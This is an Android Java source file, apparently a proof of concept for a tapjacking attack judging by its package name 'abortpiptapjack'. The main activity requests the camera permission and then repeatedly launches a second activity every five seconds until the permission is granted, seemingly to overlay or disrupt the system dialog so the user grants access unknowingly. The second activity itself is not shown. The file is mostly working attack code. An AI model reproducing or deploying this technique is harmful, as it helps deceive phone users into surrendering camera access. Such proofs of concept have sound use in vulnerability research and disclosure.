package com.poc.abortpiptapjack;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.os.Process;
import android.view.View;

import androidx.annotation.Nullable;

public class MainActivity extends Activity {

    public static boolean NEED_STOP = false;

    public void runPoc(int time) {
        // Request permission on UI thread first
        requestPermissions(new String[]{Manifest.permission.CAMERA}, 1);
        
        new Thread(()->{
            try {
                Thread.sleep(time);
                
                while (!NEED_STOP) {
                    startActivity(new Intent(MainActivity.this, PocActivity.class));
                    try {
                        Thread.sleep(5000);
                    } catch (InterruptedException e) {
                        throw new RuntimeException(e);
                    }
                }
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
        }).start();

        new Thread(()->{
            while (true) {
                try {
                    if (checkPermission(Manifest.permission.CAMERA, Process.myPid(), Process.myUid()) 
                            == PackageManager.PERMISSION_GRANTED) {
                        System.out.println("Check need stop...");
                        NEED_STOP = true;
                        break;
                    }
                    Thread.sleep(1000);
                } catch (InterruptedException e) {
                    throw new RuntimeException(e);
                }
            }
        }).start();
    }

    @Override
    protected void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.main);
        
        findViewById(R.id.button_start).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                NEED_STOP = false;
                runPoc(5);
            }
        });
    }
}
